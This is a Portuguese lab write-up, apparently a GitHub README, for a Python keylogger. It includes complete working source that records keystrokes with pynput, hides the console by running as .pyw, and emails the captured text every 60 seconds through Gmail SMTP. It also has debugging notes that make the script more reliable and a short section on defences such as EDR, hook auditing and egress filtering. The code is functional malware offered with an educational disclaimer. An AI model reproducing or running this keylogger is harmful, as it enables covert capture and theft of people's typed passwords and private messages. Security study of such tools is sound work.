# ⌨️ Simulação de Keylogger e Exfiltração via E-mail em Python

> **⚠️ Aviso Legal e Ético:** Este laboratório foi desenvolvido exclusivamente para fins educacionais e de estudo em Segurança da Informação (Análise de Ameaças e Defesa Cibernética), executado integralmente em ambiente local controlado e autorizado. O monitoramento de teclas ou captura de dados em sistemas de terceiros sem consentimento expresso é ilegal.

---

## 📋 Visão Geral do Laboratório

Neste projeto prático, foi desenvolvido um **Keylogger** em Python utilizando a biblioteca `pynput` para compreender o funcionamento de captura de eventos de teclado (hooks de entrada) no Windows, evolução para execução oculta em segundo plano (`.pyw`) e implementação de rotina automatizada de exfiltração periódica de logs via protocolo SMTP utilizando `smtplib` e `threading.Timer`.

### 🎯 Objetivos Técnicos
* Capturar eventos de teclado em tempo real utilizando `pynput.keyboard.Listener`.
* Tratar caracteres alfanuméricos e teclas especiais (`Space`, `Enter`, `Backspace`, `Tab`, `Esc`) ignorando teclas modificadoras (`Shift`, `Ctrl`, `Alt`, `Caps Lock`).
* Compreender a diferença de execução no Windows entre scripts `.py` (console visível) e `.pyw` (`pythonw.exe` em segundo plano).
* Implementar envio periódico assíncrono a cada 60 segundos via servidor SMTP autenticado (`STARTTLS`) com limpeza de buffer após cada ciclo.
* Aplicar boas práticas de sanitização de credenciais e analisar medidas de detecção e mitigação (EDR/Antivírus e monitoramento de processos).

---

## 🛠️ Tecnologias e Ferramentas Utilizadas

* **Linguagem:** Python 3.x
* **Bibliotecas:**
  * `pynput` (monitoramento de dispositivos de entrada)
  * `smtplib` e `email.mime.text` (construção e envio de mensagens SMTP)
  * `threading.Timer` (agendamento recorrente em segundo plano)
* **Ambiente de Testes:** Windows 10/11, Visual Studio Code e PowerShell
* **Provedor SMTP (Teste):** Gmail (`smtp.gmail.com`, porta `587` com `STARTTLS` e Senha de App)

---

## 💻 Arquitetura e Código-Fonte (`keylogger_email.py`)

O script final reúne a captura de teclas em memória (`log`) e uma thread temporizada que verifica a cada 60 segundos se há novos caracteres acumulados antes de abrir a conexão SMTP. *(As credenciais sensíveis foram substituídas por placeholders).*

```python
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# CONFIGURAÇÕES DE E-MAIL (Credenciais ocultadas por segurança)
EMAIL_ORIGEM = "seu_email_teste@gmail.com"
EMAIL_DESTINO = "seu_email_teste@gmail.com"
SENHA_EMAIL = "**** **** **** ****"  # Senha de App revogada/ocultada

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)

        log = ""

    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        if key.char is not None:
            log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass  # Ignorar control, shift, etc...

# Inicia o keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
```

---

## 🔍 Etapas de Execução e Evidências

### 1. Preparação do Ambiente e Dependências
Instalação das bibliotecas necessárias no PowerShell via gerenciador de pacotes do Python (`python -m pip install pynput secure-smtplib`), validando o ambiente antes da execução dos testes.

### 2. Execução Oculta no Windows (`.pyw`)
Na primeira fase do laboratório (`keylogger.py`), os registros eram salvos localmente em `log.txt`. Ao renomear o arquivo para `keylogger.pyw`, o Windows passa a executá-lo através do interpretador `pythonw.exe`, eliminando a janela de terminal e permitindo execução em segundo plano.

### 3. Implementação do Envio Automático por E-mail
Na evolução para `keylogger_email.py`, foram corrigidos pontos críticos durante a depuração:
* **Escopo e Indentação:** Garantia de que o bloco `try/except` de conexão SMTP e a limpeza `log = ""` permaneçam indentados dentro de `if log:`, evitando exceções (`UnboundLocalError`) nos ciclos sem digitação.
* **Filtro de Teclas Especiais:** Ajuste na condição `elif key == keyboard.Key.backspace:` e validação `key.char is not None` para evitar falhas de callback em teclas de controle.
* **Agendamento Contínuo:** Posicionamento de `Timer(60, enviar_email).start()` fora do `if log:` para manter o loop de verificação ativo ininterruptamente.

### 4. Validação da Exfiltração
Após iniciar o script (`py .\keylogger_email.py`) e simular digitação de teste, os pacotes de texto capturados foram recebidos automaticamente na caixa de entrada a cada 60 segundos com o assunto *"Dados capturados pelo keylogger"*, comprovando o funcionamento do fluxo completo.

---

## 🛡️ Contramedidas e Defesa Cibernética

Para mitigar ameaças baseadas em keyloggers e exfiltração SMTP em ambientes corporativos:
* **Monitoramento de Processos e Comportamento (EDR):** Alertar execuções suspeitas de `pythonw.exe` ou scripts não assinados rodando a partir de diretórios de usuário (`Documents`, `AppData`, `Temp`).
* **Auditoria de Hooks de Teclado:** Soluções de endpoint modernos monitoram chamadas de API do Windows (`SetWindowsHookEx`) utilizadas para interceptação global de entrada.
* **Controle de Saída de Rede (Egress Filtering):** Bloquear conexões SMTP diretas (portas `25`, `465`, `587`) originadas de estações de trabalho comuns no firewall de borda, restringindo o tráfego de e-mail apenas aos servidores autorizados.
* **Gerenciamento de Segredos:** Nunca armazenar senhas ou tokens em texto claro no código-fonte; utilizar variáveis de ambiente ou cofres de segredos.
